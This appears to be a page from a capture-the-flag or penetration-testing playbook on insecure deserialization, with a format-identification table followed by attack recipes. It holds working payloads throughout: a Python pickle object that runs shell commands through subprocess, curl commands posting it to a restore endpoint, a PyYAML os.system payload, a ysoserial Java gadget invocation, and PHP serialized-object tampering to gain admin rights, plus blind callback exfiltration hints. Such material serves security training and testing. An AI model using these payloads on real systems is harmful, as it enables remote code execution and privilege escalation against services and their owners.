# Path: insecure deserialization

Use when: a cookie, hidden field or "restore session / import workspace" takes a blob. CWE-502.
Note: [deserialization](../05-injection/deserialization.md).

## 1. What format is it?
Base64-decode it (`echo '<blob>' | base64 -d | xxd | head`).
| Starts with (base64 / raw) | Format | Go |
|---|---|---|
| `gASV` / `\x80\x04\x95` | Python pickle | §2 |
| `rO0AB` / `\xac\xed\x00\x05` | Java serialized | §3 |
| `O:4:"User":` / `a:2:{` (`Tzo`, `YTo`) | PHP serialize | §4 |
| `!!python/object` text | PyYAML | `!!python/object/apply:os.system ["id"]` |
| `{"__proto__":…}`, `_$$ND_FUNC$$_` | Node | [deserialization §Node](../05-injection/deserialization.md#node) |
| JSON with a signature / HMAC error on change | signed → need the key first | [next.md §secret key](next.md#a-framework-secret-key) |

## 2. Pickle (inj12)
```bash
curl -s --data-urlencode "blob=$(python scripts/injection/pickle_payload.py --read /flag/flag)" $T/restore
curl -s --data-urlencode "blob=$(python scripts/injection/pickle_payload.py --cmd 'cat /flag/flag')" $T/restore
# without the script: plain python3 (stdlib only) builds the same blob
B=$(python3 -c 'import pickle,base64,subprocess
class P:
    def __reduce__(s): return (subprocess.check_output, (["/bin/sh","-c","cat /flag/flag"],))
print(base64.b64encode(pickle.dumps(P())).decode())')
curl -s --data-urlencode "blob=$B" $T/restore
```
(Git Bash: prefix `MSYS_NO_PATHCONV=1`.)
| You see | Go |
|---|---|
| flag / command output in the page | done |
| generic error but no output | it ran blind → `--cmd 'cat /flag/flag > /app/static/x'` or `--system` + callback ([cmdi §4](cmdi.md#4-command-runs-but-you-dont-see-output)) |
| "invalid signature" | blob is HMAC'd → find the key ([next.md](next.md#a-framework-secret-key)) |

## 3. Java
`ysoserial CommonsCollections5 'cat /flag/flag' | base64 -w0` — gadget depends on libraries
(error messages / `pom.xml` in a leak name them). Blind → DNS/HTTP callback command.

## 4. PHP
Change properties in the string (`s:4:"role";s:4:"user"` → `s:5:"admin"`, fix the lengths) → admin.
Magic methods (`__wakeup`, `__destruct`) in leaked source that write files / run commands → build that object.
